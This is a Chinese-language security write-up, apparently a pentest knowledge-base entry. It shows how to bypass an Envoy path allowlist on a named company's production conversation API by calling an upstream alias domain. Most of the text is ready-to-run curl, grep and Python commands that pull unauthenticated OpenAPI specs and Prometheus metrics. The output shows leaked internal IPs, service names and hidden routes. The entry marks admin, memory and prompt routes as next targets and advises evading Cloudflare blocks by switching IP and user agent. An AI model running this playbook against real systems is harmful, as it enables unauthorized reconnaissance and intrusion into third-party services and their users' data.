# warren-endpoints 绕过 Envoy 边缘路径白名单 → 未授权 Swagger/OpenAPI + Prometheus /metrics

## 0. 原理

同一 FastAPI 后端（同一 pod 10.127.10.4:8000）挂了两个对外入口：

| 入口 | 边缘策略 | /health、/docs、/openapi.json、/metrics |
|---|---|---|
| `warren-conversation-api.investing.com`（前端生产入口） | Envoy **路径白名单**，非白名单路径命中 fault filter | 404 / 18B，正文 `fault filter abort` |
| `warren-endpoints.investing.com`（上游直连入口） | 无该白名单 | 全部 **200**，无需任何凭据 |

即：安全边界只挂在其中一个 Host 上，换成别名/上游域名即可直达同一后端。
这类「同后端多入口」在 GCP/Cloudflare+Envoy 架构里极常见，值得作为固定套路先试。

## 1. 前置条件

- 两个域名 HTTPS 可达；不需要 Cookie / Token / 账号
- 本机若有 TUN / fake-IP / 全局代理，curl 必须加 `--noproxy '*'`，证书不一致时加 `-k`
- 需要能确认两个域名落到同一后端（见 §2.3 的互证）

## 2. 复现

### 2.1 基线：边缘入口被白名单拦截

```bash
curl -sk --noproxy '*' -i https://warren-conversation-api.investing.com/health
# HTTP/1.1 404
# Server: cloudflare
# Cf-Ray: ...-NRT
#
# fault filter abort          （共 18 字节）

curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://warren-conversation-api.investing.com/docs
# 404 18
```

同时打一条业务路径做对照，证明**不是整站不可达**，而是路径白名单：

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  https://warren-conversation-api.investing.com/api/v2/suggestions
# 200
```

### 2.2 上游入口：同一批路径直通

```bash
for p in health docs openapi.json metrics; do
  curl -sk --noproxy '*' -o "w_$p" -w "$p %{http_code} %{size_download}\n" \
    "https://warren-endpoints.investing.com/$p"
done
```

实测结果：

```
health       200       21     {"status":"ok"}        （响应头 Via: 1.1 google）
docs         200     ~      Swagger UI
openapi.json 200   167330    application/json
metrics      200  1745447    text/plain; version=0.0.4
```

### 2.3 互证「同一后端」

`/metrics` 里的标签直接给出 pod 与上游信息，可与前端入口对照：

```bash
grep -oE 'http_server_name="[^"]+"|http_host="[^"]+"' w_metrics | sort -u
grep -oE 'target_info\{[^}]*\}' w_metrics
```

实测泄露：

```
target_info{deployment_environment="production",service_name="conversation-api",service_version="3d71054..."} 1.0
http_server_active_requests{http_host="10.127.10.4:8000",http_server_name="conversation-api.ai-warren.svc.cluster.local",...}
Envoy 上游名：warren-conversation-api.ams-prod-gcp.forexpros.com
```

## 3. 从泄露内容里取什么

### 3.1 OpenAPI：全量内部路由

```bash
python - <<'PY'
import json
d = json.load(open('w_openapi.json', encoding='utf-8'))
print(d['openapi'], d['info'])          # 3.1.0 / {'title': 'Warren Conversation API', ...}
ps = sorted(d['paths'])
print('paths:', len(ps))                # 45
for p in ps:
    print(p)
PY
```

高价值路径族（实测存在）：

- `memory/*`、`conversations/*`（AI 会话与记忆数据面）
- `prompt/*`（提示词配置）
- `admin/*`（credits 等管理操作）
- `centrifugo/subscribe`（实时通道 token 相关）
- `slack/*`（webhook/集成）

同时泄露：请求方法、必填参数、schema、鉴权头名称——可跳过目录爆破直接做定向探测定性。

### 3.2 /metrics：内部拓扑 + 未文档化路由

```bash
# 隐藏路由（不在 openapi.json 里）
grep -oE 'http_target="/[^"]+"' w_metrics | sort -u

# 实测新增发现
#   /health/redis
#   /api/v3/alerts/webhook
#   /v2/api/ta_analysis/status
#   /v2/api/ta_analysis/* ...
```

指标里还带真实流量路径、状态码分布、延迟直方图——可用于挑活跃接口、判断哪些路由有真实用户流量，作为下一步定向测试的优先级依据。

## 4. 判据

四条同时满足才算成立：

1. 对照入口返回 `404` + 18B 正文 `fault filter abort`（明确的中间件拦截形态，不是后端 404）；
2. 上游入口同一路径返回 `200`，且类型匹配（`application/json` / `text/plain; version=0.0.4`）；
3. `/openapi.json` 能被 `json.load` 解析成功，顶层有 `openapi` 与 `paths`（排除 SPA 回落 HTML）；
4. `/metrics` 正文含 `target_info`、`http_server_name` 等 Prometheus 指标名，且 pod/service 名能与前端入口对应同一应用。

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 404 + `fault filter abort` | 打到了受白名单约束的边缘入口；换上游/别名域名、换 Host 再试 |
| 200 但正文是 HTML 且含 `index-<hash>.js` | SPA 回落假命中，不是 Swagger；改试 `/openapi.json`、`/v3/api-docs`、`/swagger.json`、`/redoc` |
| 403 / Cloudflare 1020 | 边缘规则拦截；换出口 IP、加浏览器 UA 后重试 |
| 用 `--resolve` 指源站后返回默认站 | Host / SNI 没钉对，必须保持目标域名 |
| 个别路径 200 就以为无白名单 | 必须用 `/health`、`/docs` 这类诊断路径做基线对照，白名单通常只放行业务前缀 |
| `/metrics` 404 但 `/openapi.json` 200 | 指标端点被单独关闭或换了路径；试 `/metrics/`、`/api/metrics`、`:9090/metrics` |

## 6. 边界说明

本条只证明「边缘路径白名单可被上游入口绕过 + 未授权读取 OpenAPI 与 Prometheus 指标」，
**未证明可无凭据读取用户数据**。对泄露出的 `memory` / `conversations` / `prompt` / `admin`
路由继续探测时，保持只读优先、串行 ≥1s/请求，禁止对写接口做变更。

## 7. 相关条目

- `investing-endpoints-swagger-openapi-unauth`（id 764）：同公司但**不同服务不同入口**——
  `endpoints.investing.com` 的 API 网关 `/swagger/swagger.json`（339 路径）。
  与本条共享「找未受保护入口」的思路，但服务、路径族、验证证据均不同，不构成重复。